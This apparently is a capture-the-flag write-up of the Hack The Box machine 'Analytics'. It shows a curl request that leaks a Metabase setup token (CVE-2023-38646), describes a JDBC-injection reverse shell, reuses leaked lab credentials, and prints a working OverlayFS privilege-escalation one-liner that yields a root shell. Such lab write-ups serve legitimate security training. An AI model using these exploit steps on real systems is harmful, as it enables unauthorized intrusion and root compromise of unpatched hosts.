---
layout: post
title:  "Analytics"
date:   2026-12-18 11:16:01 -0500
categories: HTB-machine linux easy
tags: HTB CTF writeup nmap metabase cve-2023-38646 docker overlayfs ssh
---

{% raw %}
## Recon
The scan shows two open ports: `22` (SSH) and `80` (HTTP). Port 80 runs nginx 1.18.0 and redirects to `data.analytical.htb`, so I added that name to my hosts file.

| Port | Service | Details |
|------|---------|---------|
| 22 | SSH | OpenSSH |
| 80 | HTTP | nginx 1.18.0, redirects to data.analytical.htb |

The vhost `data.analytical.htb` is a Metabase login page, version 0.46.6.

## Foothold
### CVE-2023-38646, Metabase pre-auth RCE
This version of Metabase is vulnerable to CVE-2023-38646. The `/api/session/properties` endpoint leaks the `setup-token` without any login. We need that token to talk to the setup endpoints.

```bash
curl http://data.analytical.htb/api/session/properties | jq .["setup-token"]
# 249fa03d-fd94-4d5b-b94f-b4ebf3df681f
```

With the token, we can send a request to `/api/setup/validate`. This endpoint takes a database connection string, and we can inject H2 JDBC code into it. I used a `CREATE TRIGGER` with JavaScript `exec()` to run a reverse shell. After that I got a shell as the `metabase` user, but inside a Docker container, not on the real host.

## User
Inside the container, I looked at the environment variables. Some credentials were stored there in plain text.

```bash
env | grep META
# META_USER=metalytics
# META_PASS=An4lytics_ds20223#
```

These work for SSH on the real host.

```bash
ssh metalytics@analytical.htb
```

Now I can read the user flag.

```bash
cat user.txt
```

## Root
The kernel on the host is `6.2.0-25-generic` (Ubuntu 22.04). This version is vulnerable to the OverlayFS bug called GameOver(lay), which is CVE-2023-2640 and CVE-2023-32629. It lets an unprivileged user get capabilities on a file through an overlay mount inside a user namespace, and those capabilities stay when the file is copied out.

The idea is simple: copy `python3` into a folder, give it `cap_setuid`, then mount an overlay so the file with the capability shows up in the upper directory.

```bash
unshare -rm sh -c "mkdir l u w m && cp /usr/bin/python3 l/python3 && \
  setcap cap_setuid+eip l/python3 && \
  mount -t overlay overlay -o rw,lowerdir=l,upperdir=u,workdir=w m && \
  touch m/*" && \
u/python3 -c "import os;os.setuid(0);os.system('/bin/bash')"
```

That gives a root shell, and I can read the root flag.

```bash
cat /root/root.txt
```

After that I removed the overlay folders I created for the exploit.
{% endraw %}
